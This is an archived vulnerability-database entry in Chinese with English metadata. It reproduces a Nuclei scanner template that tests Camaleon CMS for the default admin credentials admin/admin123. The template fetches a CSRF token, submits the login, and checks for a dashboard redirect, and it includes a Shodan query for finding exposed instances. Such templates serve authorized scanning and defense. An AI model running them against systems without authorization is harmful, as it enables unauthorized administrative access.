---
title: 'camaleon-default-login: Camaleon CMS - Default Login'
cve: ''
severity: 高危
type: ''
vendor: tuzitio
product: Camaleon CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/camaleon/camaleon-default-login.yaml
biupoc_url: https://poc.biu.life/ti/kX_uf9NnUPXCT-PWOSvKgjJPxkyRTrtUPGciR2lH5eP5k4PKme_Mxjv-UcUQtfZe6oodV65nzZhZnTKWYsS_0w
references:
- https://github.com/owen2345/camaleon-cms/issues/715
- https://s4e.io/tools/camaleon-cms-default-login-scanner
- https://camaleon.website/admin/login
- https://medium.com/@zkregi/my-first-hand-experience-at-creating-a-cms-camaleon-for-beginners-and-programmers-e0e1f89d2f62
- https://www.sitepoint.com/up-and-running-with-camaleon-cms/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://github.com/owen2345/camaleon-cms
- https://www.tenable.com/security/research/tra-2025-09
- https://www.exploit-db.com/exploits/51446
- https://camaleon.website/docs.html
---

# camaleon-default-login: Camaleon CMS - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kX_uf9NnUPXCT-PWOSvKgjJPxkyRTrtUPGciR2lH5eP5k4PKme_Mxjv-UcUQtfZe6oodV65nzZhZnTKWYsS_0w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Camaleon CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Camaleon CMS default login credentials was discovered.

## PoC

```yaml
id: camaleon-default-login

info:
  name: Camaleon CMS - Default Login
  author: DhiyaneshDK
  severity: high
  description: |
    Camaleon CMS default login credentials was discovered.
  metadata:
    vendor: tuzitio
    product: camaleon_cms
    shodan-query: html:"camaleon_cms"
  tags: camaleon,default-login,vuln

variables:
  username: "admin"
  password: "admin123"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /admin/login HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        part: body
        internal: true
        name: nonce
        group: 1
        regex:
          - 'name="authenticity_token" value="(.*?)"'

  - raw:
      - |
        POST /admin/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        authenticity_token={{nonce}}&user%5Busername%5D={{username}}&user%5Bpassword%5D={{password}}

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'contains(location,"/admin/dashboard")'
# digest: 4a0a00473045022100bca713f43912530cea59f78cf58129e162c298aa8d165abb128fb56c554b6943022054733d218f03d03ce86645af0e4fa089015cf47e9916d95338733cfb493b98bb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_camaleon-default-login-camaleon-cms-default-login.yaml`](../../pocs/2025/2025_camaleon-default-login-camaleon-cms-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/camaleon/camaleon-default-login.yaml
- https://github.com/owen2345/camaleon-cms/issues/715
- https://s4e.io/tools/camaleon-cms-default-login-scanner
- https://camaleon.website/admin/login
- https://medium.com/@zkregi/my-first-hand-experience-at-creating-a-cms-camaleon-for-beginners-and-programmers-e0e1f89d2f62
- https://www.sitepoint.com/up-and-running-with-camaleon-cms/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://github.com/owen2345/camaleon-cms
- https://www.tenable.com/security/research/tra-2025-09
- https://www.exploit-db.com/exploits/51446
- https://camaleon.website/docs.html
